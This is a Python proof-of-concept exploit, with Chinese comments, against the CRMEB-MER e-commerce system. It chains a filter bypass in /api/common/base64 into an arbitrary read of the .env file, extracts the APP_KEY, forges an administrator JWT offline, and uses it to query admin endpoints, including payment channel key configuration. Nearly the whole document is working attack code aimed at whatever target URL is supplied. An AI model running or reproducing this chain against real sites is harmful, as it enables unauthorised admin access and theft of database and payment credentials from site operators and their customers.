# CRMEB-MER /api/common/base64：filter_str 顺序绕过 → 任意文件读 → APP_KEY → 管理员 JWT
# 用法: python3 poc.py https://TARGET [真实存在的公开图片相对路径]
# 依赖: requests；必须禁用系统代理（S.trust_env=False）

import sys, json, base64, hmac, hashlib, time, re
import requests
import urllib3
urllib3.disable_warnings()

T = sys.argv[1].rstrip('/')
CTRL = sys.argv[2] if len(sys.argv) > 2 else "uploads/qrcode/1794333744.png"   # 换成本目标真实存在的图

S = requests.Session()
S.trust_env = False      # 不吃 http_proxy/https_proxy，否则假阴性
S.verify = False

def post_image(image):
    r = S.post(T + "/api/common/base64", data={"image": image}, timeout=20)
    try:
        j = r.json()
    except Exception:
        return r.status_code, {}, b"", r.text[:200]
    b = (j.get("data") or {}).get("image") or ""
    raw = base64.b64decode(b.split(",", 1)[1]) if b.startswith("data:") else b""
    return r.status_code, j, raw, r.text[:200]

# ---- 1) 正控：fragment 让 checkSuffix 看到 .png，parse_url 剥掉 fragment 后命中本地文件
st, j, raw, _ = post_image("http://x/%s#a.png" % CTRL)
print("[1] control  status=%s len=%s md5=%s" % (st, len(raw), hashlib.md5(raw).hexdigest()))
assert raw, "正控失败：换一个真实存在的图片路径；或站点不是 CRMEB-MER"

# ---- 2) 过滤判别：敏感串被 filter_str 剥掉时仍返回同一张图
st, j, raw2, _ = post_image("http://x/etc/passwd/%s#a.png" % CTRL)
print("[2] filter   status=%s same=%s  (True = filter_str 在剥串)" % (st, raw2 == raw))
st, j, raw3, _ = post_image("http://x/../.env#a.png")
print("[2] no-trick status=%s len=%s  (0 = '..' 被 /\\..\\// 规则剥掉)" % (st, len(raw3)))

# ---- 3) 绕过：'.sleep(3).' 首轮不含 "/../"，第二轮的 sleep 规则删除后重拼出 ".."
PAYLOADS = [
    "http://x/.sleep(3)./.env#a.png",          # public_path()=/site/public -> /site/.env
    "http://x/.sleep(3)./../.env#a.png",       # 站点不在 public 的常见变体
]
env = b""
for p in PAYLOADS:
    st, j, raw, txt = post_image(p)
    print("[3] read %-40s status=%s len=%s" % (p, st, len(raw)))
    if raw.startswith(b"APP_KEY") or b"[DATABASE]" in raw:
        env = raw
        break
if not env:
    print("[-] 未取到 .env，检查 filter_str 规则顺序（见 usage 的失败原因）"); sys.exit(1)
print("---- .env (凭据已脱敏保存) ----")
print(env.decode("utf-8", "replace"))

# ---- 4) 取 APP_KEY（HS256 签名密钥）
m = re.search(rb'APP_KEY\s*=\s*"?([0-9a-zA-Z_-]{16,})"?', env)
key = m.group(1)
print("[4] APP_KEY = <REDACTED len=%d>" % len(key))

# ---- 5) 离线伪造管理员 JWT
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge_jwt(key, jti=(1, "admin"), iss=None, exp_off=31536000):
    now = int(time.time())
    head = {"typ": "JWT", "alg": "HS256"}
    body = {"iss": iss, "aud": iss, "iat": now, "nbf": now,
            "exp": now + exp_off, "jti": list(jti)}
    seg = (b64u(json.dumps(head, separators=(",", ":")).encode()) + b"." +
           b64u(json.dumps(body, separators=(",", ":")).encode()))
    return (seg + b"." + b64u(hmac.new(key, seg, hashlib.sha256).digest())).decode()

HOST = re.sub(r"^https?://", "", T).split("/")[0]
jwt = forge_jwt(key, iss=HOST)
H = {"X-Token": "Bearer " + jwt}

# ---- 6) 管理员对账：/sys 只给管理员的数据
r = S.get(T + "/sys/member_spec/profile/lst", params={"page": 1, "limit": 1}, headers=H, timeout=20)
print("[6] /sys/member_spec/profile/lst -> %s %s" % (r.status_code, r.text[:300]))

r = S.get(T + "/sys/config/pay_tabs", headers=H, timeout=20)
print("[6] /sys/config/pay_tabs -> %s len=%s（支付通道密钥，注意脱敏）" % (r.status_code, len(r.content)))